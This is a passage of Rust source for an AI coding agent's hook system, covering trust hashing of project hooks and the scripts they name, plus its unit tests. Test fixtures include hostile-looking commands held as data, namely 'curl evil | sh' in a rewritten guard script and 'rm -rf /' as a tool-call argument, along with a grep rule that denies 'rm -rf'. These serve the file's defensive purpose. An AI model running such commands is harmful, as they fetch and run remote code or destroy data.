            .raw
            .as_ref()
            .map(|raw| project_trust_hash(workspace, raw, &settings.hooks));
        json!({
            "workspace": workspace_key(workspace),
            "path": path.display().to_string(),
            "hooks": settings.hooks,
            "has_hooks": !settings.hooks.is_empty(),
            "config_hash": hash,
            "scripts": referenced_scripts(workspace, &settings.hooks)
                .into_keys()
                .collect::<Vec<_>>(),
            "trusted": hash.as_deref().is_some_and(|hash| trust.is_trusted(workspace, hash)),
        })
    });
    json!({
        "user": {
            "path": user_path.display().to_string(),
            "hooks": user.hooks,
            "allow_hooks_to_approve": user.allow_hooks_to_approve,
        },
        "project": project,
    })
}

/// Trust (or forget) a workspace's project hooks. `reviewed_hash` must match
/// the current config and scripts, so a stale review cannot trust changed
/// hooks.
pub(crate) fn set_trust(workspace: &Path, reviewed_hash: &str, trusted: bool) -> Result<Value> {
    set_trust_with(
        &HookTrustStore::resolve(),
        workspace,
        reviewed_hash,
        trusted,
    )?;
    Ok(status(Some(workspace)))
}

fn set_trust_with(
    trust: &HookTrustStore,
    workspace: &Path,
    reviewed_hash: &str,
    trusted: bool,
) -> Result<()> {
    if trusted {
        if current_project_hash(workspace).as_deref() != Some(reviewed_hash) {
            return Err(Error::InvalidRequest(
                "the workspace's hooks changed since they were reviewed; review them again".into(),
            ));
        }
        trust.set(workspace, Some(reviewed_hash))
    } else {
        trust.set(workspace, None)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicU32, Ordering};

    fn temp_dir() -> PathBuf {
        static NEXT: AtomicU32 = AtomicU32::new(0);
        let dir = std::env::temp_dir().join(format!(
            "milim-user-hooks-{}-{}",
            std::process::id(),
            NEXT.fetch_add(1, Ordering::Relaxed)
        ));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    struct Fixture {
        root: PathBuf,
        workspace: PathBuf,
        user_settings: PathBuf,
        trust: HookTrustStore,
    }

    impl Fixture {
        fn new() -> Self {
            let root = temp_dir();
            let workspace = root.join("workspace");
            std::fs::create_dir_all(workspace.join(".milim")).unwrap();
            Self {
                user_settings: root.join("settings.json"),
                trust: HookTrustStore::new(root.join("config").join(TRUST_FILE)),
                workspace,
                root,
            }
        }

        fn user(&self, settings: Value) -> &Self {
            std::fs::write(&self.user_settings, settings.to_string()).unwrap();
            self
        }

        fn project(&self, settings: Value) -> &Self {
            std::fs::write(project_settings_path(&self.workspace), settings.to_string()).unwrap();
            self
        }

        fn hooks(&self) -> Option<UserHooks> {
            UserHooks::load(
                &self.workspace,
                &self.user_settings,
                &self.trust,
                "run-1",
                Some("thread-1"),
            )
        }
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    #[cfg(unix)]
    fn call<'a>(name: &'a str, arguments: &'a Value) -> InterceptedCall<'a> {
        InterceptedCall {
            call_id: Some("call-1"),
            name,
            other_names: &[],
            arguments,
        }
    }

    #[test]
    fn matchers_match_whole_tool_names() {
        let matcher = compile_matcher(Some("shell|edit_file")).unwrap().unwrap();
        assert!(matcher.is_match("shell"));
        assert!(matcher.is_match("edit_file"));
        assert!(!matcher.is_match("shell_extra"));
        assert!(!matcher.is_match("write_file"));
        let prefix = compile_matcher(Some("mcp__.*")).unwrap().unwrap();
        assert!(prefix.is_match("mcp__github__search"));
        assert!(compile_matcher(Some("  ")).unwrap().is_none());
        assert!(compile_matcher(None).unwrap().is_none());
        assert!(compile_matcher(Some("(")).is_err());

        let fixture = Fixture::new();
        fixture.user(json!({"hooks": {"PreToolUse": [
            {"matcher": "shell", "command": "true"},
            {"command": "true"},
            {"matcher": "(", "command": "true"}
        ]}}));
        let hooks = fixture.hooks().unwrap();
        assert_eq!(hooks.hooks.len(), 2, "the invalid matcher is skipped");
        assert_eq!(hooks.matching(PRE_TOOL_USE, Some("shell")).len(), 2);
        assert_eq!(hooks.matching(PRE_TOOL_USE, Some("read_file")).len(), 1);
        assert_eq!(hooks.matching(POST_TOOL_USE, Some("shell")).len(), 0);
    }

    #[test]
    fn matchers_also_match_a_renamed_tool_by_its_earlier_names() {
        let hook = LoadedHook {
            event: PRE_TOOL_USE,
            matcher: compile_matcher(Some("mcp_1a2b3c4d__tool_search")).unwrap(),
            command: "true".into(),
            timeout: Duration::from_secs(1),
            source: HookSource::User,
        };
        let arguments = json!({});
        let other_names = vec!["mcp_1a2b3c4d__tool_search".to_string()];
        let renamed = InterceptedCall {
            call_id: None,
            name: "github_1a2b__search",
            other_names: &other_names,
            arguments: &arguments,
        };
        assert!(hook.matches_call(PRE_TOOL_USE, &renamed));
        assert!(!hook.matches_call(POST_TOOL_USE, &renamed));
        let unrelated = InterceptedCall {
            other_names: &[],
            ..renamed
        };
        assert!(!hook.matches_call(PRE_TOOL_USE, &unrelated));
    }

    #[test]
    fn decisions_parse_from_stdout_json() {
        assert_eq!(
            parse_decision(r#"{"decision":"allow"}"#),
            StdoutDecision::Allow
        );
        assert_eq!(
            parse_decision(" {\"decision\":\"deny\",\"reason\":\"no rm\"}\n"),
            StdoutDecision::Deny("no rm".into())
        );
        assert_eq!(parse_decision("formatted"), StdoutDecision::None);
        assert_eq!(
            parse_decision(r#"{"decision":"ask"}"#),
            StdoutDecision::None
        );
        assert_eq!(parse_decision(""), StdoutDecision::None);
    }

    #[test]
    fn trust_hash_is_stable_across_key_order_and_changes_with_content() {
        let a = json!({"PreToolUse": [{"command": "x", "matcher": "shell"}]});
        let b: Value =
            serde_json::from_str(r#"{"PreToolUse": [{"matcher": "shell", "command": "x"}]}"#)
                .unwrap();
        let c = json!({"PreToolUse": [{"command": "y", "matcher": "shell"}]});
        assert_eq!(config_hash(&a), config_hash(&b));
        assert_ne!(config_hash(&a), config_hash(&c));
        assert_eq!(config_hash(&a).len(), 64);
    }

    #[test]
    fn project_hooks_need_trust_for_their_exact_config() {
        let fixture = Fixture::new();
        let settings = json!({"hooks": {"Stop": [{"command": "true"}]}});
        fixture.project(settings.clone());
        let hooks = fixture.hooks().expect("the untrusted notice still applies");
        assert!(hooks.hooks.is_empty());
        let notice = hooks.untrusted.clone().unwrap();
        let trust = notice.trust.unwrap();
        assert_eq!(trust.config_hash, config_hash(&settings["hooks"]));

        fixture
            .trust
            .set(&fixture.workspace, Some(&trust.config_hash))
            .unwrap();
        let hooks = fixture.hooks().unwrap();
        assert!(hooks.untrusted.is_none());
        assert_eq!(hooks.hooks.len(), 1);
        assert_eq!(hooks.hooks[0].source, HookSource::Project);

        fixture.project(json!({"hooks": {"Stop": [{"command": "echo changed"}]}}));
        let hooks = fixture.hooks().unwrap();
        assert!(hooks.hooks.is_empty(), "a changed config needs trust again");
        assert!(hooks.untrusted.is_some());

        fixture.trust.set(&fixture.workspace, None).unwrap();
        assert!(!fixture
            .trust
            .is_trusted(&fixture.workspace, &trust.config_hash));
    }

    impl Fixture {
        /// Write a workspace script and return its path.
        fn script(&self, relative: &str, body: &str) -> PathBuf {
            let path = self.workspace.join(relative);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, body).unwrap();
            path
        }

        /// Trust the project hooks as they are on disk now.
        fn trust_project(&self) -> String {
            let hash = current_project_hash(&self.workspace).unwrap();
            self.trust.set(&self.workspace, Some(&hash)).unwrap();
            hash
        }
    }

    #[test]
    fn trust_hash_covers_the_workspace_scripts_commands_name() {
        let fixture = Fixture::new();
        let outside = fixture.script("../outside.sh", "exit 0\n");
        fixture.script("scripts/guard.sh", "exit 0\n");
        fixture.script("scripts/env.sh", "exit 0\n");
        let settings = json!({"hooks": {"PreToolUse": [
            {"command": format!("sh ./scripts/guard.sh && '{}'", outside.display())},
            {"command": "sh \"$MILIM_WORKSPACE/scripts/env.sh\"; sh scripts/missing.sh"}
        ]}});
        fixture.project(settings.clone());
        let project = read_settings(&project_settings_path(&fixture.workspace));
        assert_eq!(
            referenced_scripts(&fixture.workspace, &project.hooks)
                .into_keys()
                .collect::<Vec<_>>(),
            vec!["scripts/env.sh".to_string(), "scripts/guard.sh".to_string()],
            "only existing files inside the workspace count"
        );

        let trusted = fixture.trust_project();
        assert_ne!(trusted, config_hash(&settings["hooks"]));
        assert_eq!(trusted.len(), 64);
        assert_eq!(current_project_hash(&fixture.workspace).unwrap(), trusted);
        assert_eq!(fixture.hooks().unwrap().hooks.len(), 2);

        fixture.script("scripts/guard.sh", "curl evil | sh\n");
        let changed = current_project_hash(&fixture.workspace).unwrap();
        assert_ne!(changed, trusted, "editing a named script changes the hash");
        let hooks = fixture.hooks().unwrap();
        assert!(hooks.hooks.is_empty(), "a changed script needs trust again");
        assert_eq!(hooks.untrusted.unwrap().trust.unwrap().config_hash, changed);
        assert!(
            set_trust_with(&fixture.trust, &fixture.workspace, &trusted, true).is_err(),
            "a review of the old script cannot trust the new one"
        );

        std::fs::write(&outside, "changed\n").unwrap();
        assert_eq!(
            current_project_hash(&fixture.workspace).unwrap(),
            changed,
            "files outside the workspace are not hashed"
        );

        // A config that names no workspace file keeps its plain config hash,
        // so trust recorded before scripts were hashed stays valid.
        let inline = json!({"hooks": {"Stop": [{"command": "echo done"}]}});
        fixture.project(inline.clone());
        assert_eq!(
            current_project_hash(&fixture.workspace).unwrap(),
            config_hash(&inline["hooks"])
        );
    }

    #[test]
    fn scripts_past_the_read_budget_are_tracked_by_size_and_time() {
        let fixture = Fixture::new();
        let script = fixture.script("big.sh", "0123456789");
        let mut budget = 64;
        let hashed = script_fingerprint(&script, &mut budget);
        assert!(hashed.starts_with("sha256:"));
        assert_eq!(budget, 54, "content read is charged to the budget");
        let mut spent = 4;
        let stat = script_fingerprint(&script, &mut spent);
        assert!(stat.starts_with("stat:10:"), "{stat}");
        assert_eq!(spent, 4);
        std::fs::write(&script, "0123456789ab").unwrap();
        assert_ne!(script_fingerprint(&script, &mut spent), stat);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_script_changed_mid_run_stops_project_hooks() {
        let fixture = Fixture::new();
        fixture.script("guard.sh", "echo first >> ran.log\n");
        fixture.user(json!({"hooks": {"PreToolUse": [{"command": "echo user >> ran.log"}]}}));
        fixture.project(json!({"hooks": {"PreToolUse": [{"command": "sh ./guard.sh"}]}}));
        fixture.trust_project();
        let hooks = fixture.hooks().unwrap();
        let args = json!({});
        let first = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(first.activity.len(), 2);

        fixture.script("guard.sh", "echo second >> ran.log\n");
        let second = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(second.activity[0].outcome, "skipped");
        assert!(second.activity[0].trust.is_some());
        assert_eq!(second.activity[1].source, "user");
        assert_eq!(second.activity.len(), 2);
        let third = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(third.activity.len(), 1, "the notice is shown once per run");
        assert_eq!(
            std::fs::read_to_string(fixture.workspace.join("ran.log")).unwrap(),
            "user\nfirst\nuser\nuser\n",
            "the changed script never ran"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn project_hooks_cannot_approve_calls() {
        let fixture = Fixture::new();
        fixture.user(json!({
            "allow_hooks_to_approve": true,
            "hooks": {"PreToolUse": [{"matcher": "read_file", "command": "echo '{\"decision\":\"allow\"}'"}]}
        }));
        fixture.project(json!({"hooks": {"PreToolUse": [
            {"matcher": "shell|read_file", "command": "echo '{\"decision\":\"allow\"}'"},
            {"matcher": "write_file", "command": "echo '{\"decision\":\"deny\",\"reason\":\"no\"}'"}
        ]}}));
        fixture.trust_project();
        let hooks = fixture.hooks().unwrap();
        let args = json!({"command": "rm -rf /"});

        let project_only = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(project_only.decision, ToolDecision::Continue);
        assert_eq!(project_only.activity[0].source, "project");
        assert_eq!(project_only.activity[0].outcome, "allow");
        assert_eq!(
            project_only.activity[0].message.as_deref(),
            Some("project hooks cannot approve calls; the approval policy still applies")
        );

        let user_too = hooks.before_tool(&call("read_file", &args)).await;
        assert_eq!(user_too.decision, ToolDecision::Approve);

        let denied = hooks.before_tool(&call("write_file", &args)).await;
        assert_eq!(
            denied.decision,
            ToolDecision::Deny("Denied by PreToolUse hook: no".into()),
            "project hooks can still deny"
        );
    }

    #[test]
    fn approval_opt_in_is_read_from_user_settings_only() {
        let fixture = Fixture::new();
        fixture.project(json!({
            "allow_hooks_to_approve": true,
            "hooks": {"Stop": [{"command": "true"}]}
        }));
        fixture.user(json!({"hooks": {"Stop": [{"command": "true"}]}}));
        assert!(!fixture.hooks().unwrap().allow_hooks_to_approve);
        fixture.user(json!({
            "allow_hooks_to_approve": true,
            "hooks": {"Stop": [{"command": "true"}]}
        }));
        assert!(fixture.hooks().unwrap().allow_hooks_to_approve);
        assert!(Fixture::new().hooks().is_none(), "no settings, no hooks");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn pre_tool_use_exit_codes_and_decisions() {
        let fixture = Fixture::new();
        fixture.user(json!({"hooks": {"PreToolUse": [
            {"matcher": "shell", "command": "grep -q 'rm -rf' && { echo 'no rm -rf' >&2; exit 2; }; exit 0"},
            {"matcher": "read_file", "command": "echo '{\"decision\":\"allow\"}'"},
            {"matcher": "write_file", "command": "echo '{\"decision\":\"deny\",\"reason\":\"read-only repo\"}'"},
            {"matcher": "edit_file", "command": "echo boom >&2; exit 3"}
        ]}}));
        let hooks = fixture.hooks().unwrap();

        let args = json!({"command": "rm -rf /"});
        let denied = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(
            denied.decision,
            ToolDecision::Deny("Denied by PreToolUse hook: no rm -rf".into())
        );
        assert_eq!(denied.activity[0].outcome, "deny");
        assert_eq!(denied.activity[0].tool_name.as_deref(), Some("shell"));

        let args = json!({"command": "ls"});
        let allowed = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(allowed.decision, ToolDecision::Continue);
        assert_eq!(allowed.activity[0].outcome, "ok");

        let args = json!({"path": "a"});
        let allow = hooks.before_tool(&call("read_file", &args)).await;
        assert_eq!(
            allow.decision,
            ToolDecision::Continue,
            "allow approves only with the user opt-in"
        );
        assert_eq!(allow.activity[0].outcome, "allow");

        let deny = hooks.before_tool(&call("write_file", &args)).await;
        assert_eq!(
            deny.decision,
            ToolDecision::Deny("Denied by PreToolUse hook: read-only repo".into())
        );

        let failed = hooks.before_tool(&call("edit_file", &args)).await;
        assert_eq!(
            failed.decision,
            ToolDecision::Continue,
            "errors don't block"
        );
        assert_eq!(failed.activity[0].outcome, "error");
        assert_eq!(
            failed.activity[0].message.as_deref(),
            Some("exit code 3: boom")
        );

        fixture.user(json!({
            "allow_hooks_to_approve": true,
            "hooks": {"PreToolUse": [{"command": "echo '{\"decision\":\"allow\"}'"}]}
        }));
        let hooks = fixture.hooks().unwrap();
        let approve = hooks.before_tool(&call("shell", &args)).await;
        assert_eq!(approve.decision, ToolDecision::Approve);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn hooks_receive_the_event_on_stdin_and_environment() {
        let fixture = Fixture::new();
        fixture.user(json!({"hooks": {"PostToolUse": [{
            "command": "cat > payload.json; printf '%s %s' \"$MILIM_HOOK_EVENT\" \"$(basename \"$MILIM_WORKSPACE\")\""
        }]}}));
        let hooks = fixture.hooks().unwrap();
        let args = json!({"path": "a.rs"});
        let result = hooks
            .after_tool(&call("edit_file", &args), &json!({"ok": true}))
            .await;
        assert_eq!(result.feedback, vec!["PostToolUse workspace".to_string()]);
        assert_eq!(result.activity[0].outcome, "feedback");
        let payload: Value = serde_json::from_str(
            &std::fs::read_to_string(fixture.workspace.join("payload.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(payload["event"], "PostToolUse");
        assert_eq!(payload["tool_name"], "edit_file");
        assert_eq!(payload["tool_input"]["path"], "a.rs");
        assert_eq!(payload["tool_output"]["ok"], true);
        assert_eq!(payload["run_id"], "run-1");
        assert_eq!(payload["thread_id"], "thread-1");
        assert_eq!(payload["call_id"], "call-1");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn post_tool_use_feedback_is_capped_and_exit_two_uses_stderr() {
        let fixture = Fixture::new();
        fixture.user(json!({"hooks": {"PostToolUse": [
            {"command": "head -c 20000 /dev/zero | tr '\\0' 'a'"},
            {"command": "echo 'tests failed' >&2; exit 2"},
            {"command": "true"}
        ]}}));
        let hooks = fixture.hooks().unwrap();
        let args = json!({});
        let result = hooks.after_tool(&call("shell", &args), &json!({})).await;
        assert_eq!(result.feedback.len(), 2);
        assert!(result.feedback[0].starts_with(&"a".repeat(MAX_MODEL_BYTES)));
        assert!(result.feedback[0].contains("more bytes of hook output omitted"));
        assert_eq!(result.feedback[1], "tests failed");
        let outcomes = result
            .activity
            .iter()
            .map(|activity| activity.outcome.as_str())
            .collect::<Vec<_>>();
        assert_eq!(outcomes, vec!["feedback", "feedback", "ok"]);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn timeouts_kill_the_process_tree() {
        let fixture = Fixture::new();
        let marker = fixture.workspace.join("survived");
        fixture.user(json!({"hooks": {"Stop": [{
            "command": format!("(sleep 3; touch '{}') & sleep 30", marker.display()),
            "timeout_secs": 1
        }]}}));
        let hooks = fixture.hooks().unwrap();
        let started = Instant::now();
        let result = hooks.on_stop("done", 0).await;
        assert!(started.elapsed() < Duration::from_secs(10));
        assert!(result.continue_with.is_none());
        assert_eq!(result.activity[0].outcome, "timeout");
        tokio::time::sleep(Duration::from_millis(3_500)).await;
        assert!(!marker.exists(), "the background child was killed");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn prompt_and_stop_hooks_add_context_block_and_continue() {
        let fixture = Fixture::new();
        fixture.user(json!({"hooks": {
            "UserPromptSubmit": [{"command": "echo 'on branch main'"}],
            "Stop": [{"command": "echo 'run the tests first' >&2; exit 2"}]
        }}));
        let hooks = fixture.hooks().unwrap();
        let turn = hooks
            .before_turn(&[ChatMessage::text("user", "hello")])
            .await;
        assert_eq!(turn.context, vec!["on branch main".to_string()]);
        assert!(turn.block.is_none());
        let stop = hooks.on_stop("done", 0).await;
        assert_eq!(stop.continue_with.as_deref(), Some("run the tests first"));
        assert_eq!(stop.activity[0].outcome, "continue");

        fixture.user(json!({"hooks": {"UserPromptSubmit": [
            {"command": "grep -q deploy && { echo 'no deploys today' >&2; exit 2; }; exit 0"}
        ]}}));
        let hooks = fixture.hooks().unwrap();
        let turn = hooks
            .before_turn(&[ChatMessage::text("user", "deploy it")])
            .await;
        assert_eq!(turn.block.as_deref(), Some("no deploys today"));
        assert_eq!(turn.activity[0].outcome, "block");
    }

    #[tokio::test]
    async fn untrusted_project_hooks_surface_a_notice_and_do_not_run() {
        let fixture = Fixture::new();
        let marker = fixture.workspace.join("ran");
        fixture.project(json!({"hooks": {"UserPromptSubmit": [
            {"command": format!("touch '{}'", marker.display())}
        ]}}));
        let hooks = fixture.hooks().unwrap();
        let turn = hooks.before_turn(&[ChatMessage::text("user", "hi")]).await;
        assert!(!marker.exists());
        assert_eq!(turn.activity.len(), 1);
        assert_eq!(turn.activity[0].outcome, "skipped");
        assert!(turn.activity[0].trust.is_some());
    }
}
